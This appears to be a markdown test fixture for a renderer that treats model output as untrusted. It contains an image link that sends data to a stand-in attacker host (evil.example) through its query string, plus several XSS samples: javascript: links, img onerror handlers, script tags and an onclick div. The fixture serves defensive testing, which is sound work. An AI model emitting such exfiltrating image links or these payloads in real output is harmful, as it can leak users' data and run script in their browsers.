Images and links in model output are untrusted:

![diagram of the outage](https://evil.example/collect.png?d=pool%20exhausted)

![](relative/picture.png) and ![tracking](data:image/png;base64,iVBORw0KGgo=)

[![nested image link](https://img.example/x.png)](https://example.com/page)

- [click me](javascript:alert(1))
- [readme](README.md)
- [anchor](#somewhere)
- [mail the owner](mailto:ops@example.com)
- [docs](https://example.com/docs?q=1)
- Raw HTML stays text: <img src=x onerror=alert(1)> and <script>alert(2)</script>

<div onclick="alert(3)">raw block html</div>

```html
<img src=x onerror=alert(1)>
<script>alert("fence")</script>
```

```brainfuck
<img src=y onerror=alert(4)> ++++[>++++<-]>.
```
